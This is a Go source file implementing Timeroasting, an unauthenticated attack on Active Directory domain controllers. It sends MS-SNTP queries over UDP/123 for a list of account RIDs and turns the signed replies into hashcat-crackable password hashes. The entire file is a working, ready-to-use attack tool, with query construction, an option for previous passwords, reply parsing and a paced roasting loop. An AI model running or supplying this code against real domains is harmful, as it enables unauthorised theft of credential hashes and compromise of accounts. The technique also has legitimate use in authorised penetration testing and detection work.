// Package sntp implements Timeroasting (Tom Tervoort / SecuraBV): an
// unauthenticated MS-SNTP exchange over UDP/123 where the DC signs its NTP
// reply with MD5(MD4(computer-account-password) . reply[:48]). The signature
// is a crackable hash for any account RID, no credentials needed.
package sntp

import (
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"net"
	"strconv"
	"time"
)

// ntpPrefix is the fixed 48-byte client NTP request (first byte 0xdb = LI=3,
// VN=3, Mode=3) used by the reference implementation.
const ntpPrefix = "db0011e9000000000001000000000000e1b8407debc7e50600000000000000000000000000000000e1b8428bffbfcd0a"

// keyFlag sets bit 31 of the key identifier to request the account's previous
// password instead of the current one (reference tool's -l).
func keyFlag(oldPwd bool) uint32 {
	if oldPwd {
		return 1 << 31
	}
	return 0
}

// BuildQuery returns the 68-byte SNTP request targeting rid: the 48-byte NTP
// prefix, the 4-byte little-endian key identifier (rid XOR keyflag), and 16
// zero bytes where the server writes its MD5 signature.
func BuildQuery(rid uint32, oldPwd bool) []byte {
	prefix, _ := hex.DecodeString(ntpPrefix)
	buf := make([]byte, 68)
	copy(buf, prefix)
	binary.LittleEndian.PutUint32(buf[48:52], rid^keyFlag(oldPwd))
	return buf
}

// Result is one roasted account: the RID echoed by the server and the
// hashcat -m 31300 line.
type Result struct {
	RID  uint32
	Hash string
}

// ParseReply decodes a 68-byte SNTP reply into the echoed RID and the hashcat
// line "<rid>:$sntp-ms$<md5hex>$<salthex>" (salt = reply[:48], md5 = reply[52:]).
func ParseReply(reply []byte, oldPwd bool) (Result, bool) {
	if len(reply) != 68 {
		return Result{}, false
	}
	salt := reply[:48]
	rid := binary.LittleEndian.Uint32(reply[48:52]) ^ keyFlag(oldPwd)
	md5 := reply[52:68]
	line := fmt.Sprintf("%d:$sntp-ms$%s$%s", rid, hex.EncodeToString(md5), hex.EncodeToString(salt))
	return Result{RID: rid, Hash: line}, true
}

// Roast sends one query per RID to host:port over UDP and collects the signed
// replies. A background sender paces queries at rate apart; the reader returns
// once no reply arrives for idle (the server simply ignores unknown RIDs, so
// silence is the only end signal). Results are deduped by the echoed RID.
func Roast(host string, port int, rids []uint32, oldPwd bool, rate, idle time.Duration) ([]Result, error) {
	conn, err := net.Dial("udp", net.JoinHostPort(host, strconv.Itoa(port)))
	if err != nil {
		return nil, err
	}
	defer conn.Close()

	done := make(chan struct{})
	go func() {
		for _, rid := range rids {
			conn.Write(BuildQuery(rid, oldPwd))
			time.Sleep(rate)
		}
		close(done)
	}()

	seen := map[uint32]bool{}
	var out []Result
	buf := make([]byte, 120)
	last := time.Now()
	for {
		conn.SetReadDeadline(time.Now().Add(300 * time.Millisecond))
		n, err := conn.Read(buf)
		if err != nil {
			// Unknown RIDs get no reply, so silence is expected while the sender
			// is still working. Stop only once it is done and idle has elapsed
			// with no further reply.
			sent := false
			select {
			case <-done:
				sent = true
			default:
			}
			if sent && time.Since(last) > idle {
				break
			}
			continue
		}
		last = time.Now()
		if r, ok := ParseReply(buf[:n], oldPwd); ok && !seen[r.RID] {
			seen[r.RID] = true
			out = append(out, r)
		}
	}
	return out, nil
}
